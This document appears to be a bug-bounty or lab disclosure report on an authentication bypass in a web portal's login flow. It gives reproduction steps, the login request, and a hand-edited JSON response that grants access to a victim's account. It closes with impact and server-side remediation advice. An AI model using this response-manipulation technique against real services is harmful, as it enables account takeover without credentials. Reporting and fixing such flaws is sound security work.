## Title
MTN MoMAD Portal - Authentication Bypass and Account Takeover via Response Manipulation

## Description
**Affected URL:** https://mtnbusiness.pwnedbox.site/app/login (initiated from https://mtnbusiness.pwnedbox.site/)

A broken authentication / client-side trust vulnerability exists in the login flow of the MTN MoMAD Portal on `mtnbusiness.pwnedbox.site`. When a user authenticates via `POST /app/login`, the server returns a JSON payload containing `"error": false` along with the user's profile object (`id`, `name`, `email`, `company`, `role`, `balance`, `campaigns`), whereas failed logins return `"error": true` and `"response": null`. Because the frontend relies solely on this client-side JSON response to render the authenticated dashboard without validating a server-side session token, an attacker can log into their own account to capture a valid response structure, initiate a login attempt for a victim's email with an arbitrary password, and replace the failed response with the valid response object (substituting the victim's email) to bypass authentication.

## Steps to Reproduce
1. Log in to `https://mtnbusiness.pwnedbox.site/` using valid attacker credentials (`attacker@mtnbusiness.com` / `attacker@1234`) and copy the `200 OK` JSON response from `POST /app/login`.
2. Return to the login screen, enter a victim's business email (`victim@mtnbusiness.com`) with any invalid password (e.g., `123456`), click **Sign In**, and intercept the server response to `POST /app/login` in a proxy tool (e.g., Burp Suite).
3. Replace the failed JSON response (`{"error":true,"response":null,"message":"Invalid email or password."}`) with the captured valid response JSON, updating `"email"` to `"victim@mtnbusiness.com"`, and forward the response to the browser.
4. Observe that the application bypasses password validation and grants access to the MoMAD portal under `victim@mtnbusiness.com`.

## POC (Proof of Concept)
**Target Endpoint:** `https://mtnbusiness.pwnedbox.site/app/login`

**HTTP Request (Victim Login Attempt):**
```http
POST /app/login HTTP/2
Host: mtnbusiness.pwnedbox.site
Content-Type: application/json
Content-Length: 164

{
  "params": {
    "updates": [
      {
        "param": "user",
        "value": {
          "userEmail": "victim@mtnbusiness.com",
          "userPassword": "123456"
        },
        "op": "a"
      },
      {
        "param": "gateway",
        "value": false,
        "op": "a"
      }
    ]
  }
}
```

**Original HTTP Response:**
```json
{
  "error": true,
  "response": null,
  "message": "Invalid email or password."
}
```

**Manipulated HTTP Response:**
```json
{
  "error": false,
  "response": {
    "id": "/2",
    "name": "Attacker Test",
    "email": "victim@mtnbusiness.com",
    "company": "Red Team Security",
    "role": "Advertiser",
    "phone": "+234 802 100 2000",
    "balance": 50000,
    "campaigns": [
      {
        "name": "Recon Test Campaign",
        "status": "Paused",
        "impressions": 5200,
        "spend": 1800
      }
    ]
  }
}
```

**Visual Evidence:**
- Valid login capture (`attacker@mtnbusiness.com`) showing the structure of a successful `POST /app/login` JSON response.
  <img width="1877" height="897" alt="image" src="https://github.com/user-attachments/assets/18c37429-5fba-44ca-91cb-e2d871652d46" /><br><br>

- Victim login attempt (`victim@mtnbusiness.com` with invalid password `123456`) returning `"error":true` and `"response":null`.
  <img width="1882" height="947" alt="image" src="https://github.com/user-attachments/assets/1e484ed8-5735-4da3-a16b-fe309f1acdf4" /><br><br>

- Proxy response manipulation replacing the error payload with `"error":false` and `"email":"victim@mtnbusiness.com"`.
  <img width="960" height="712" alt="image" src="https://github.com/user-attachments/assets/a0a3bae9-1623-419b-8af9-c725b413b182" /><br><br>

- Authenticated MTN MoMAD dashboard displaying an active session for `victim@mtnbusiness.com` (`Wallet Balance: ₦50,000`, `Campaigns: Recon Test Campaign`).
  <img width="902" height="557" alt="image" src="https://github.com/user-attachments/assets/02c313f2-a118-41fc-85e9-fc8284aa8a26" /><br>


## Impact
Because authentication state and user identity are trusted directly from the client-side login response:
- **Authentication Bypass & Account Impersonation:** Any unauthenticated attacker knowing a business partner's email address can bypass password verification and access the MoMAD dashboard under the victim's identity.
- **Unauthorized Portal Access:** Attackers can interact with client-side portal views, campaigns, and wallet balances without valid credentials.

## Remediation
1. **Enforce Server-Side Session Authentication:** Validate credentials strictly on the backend and issue a cryptographically signed, server-managed session cookie (`Set-Cookie` with `HttpOnly`, `Secure`, and `SameSite=Strict`) only after password verification succeeds.
2. **Fetch User Data via Authenticated Endpoints:** Do not hydrate user identity, roles, or balances directly from the login response payload; require subsequent dashboard views and API calls to authenticate via the server-side session token.
3. **Implement Login Rate Limiting:** Enforce brute-force protections and progressive delays on `POST /app/login` to prevent credential guessing and account enumeration.
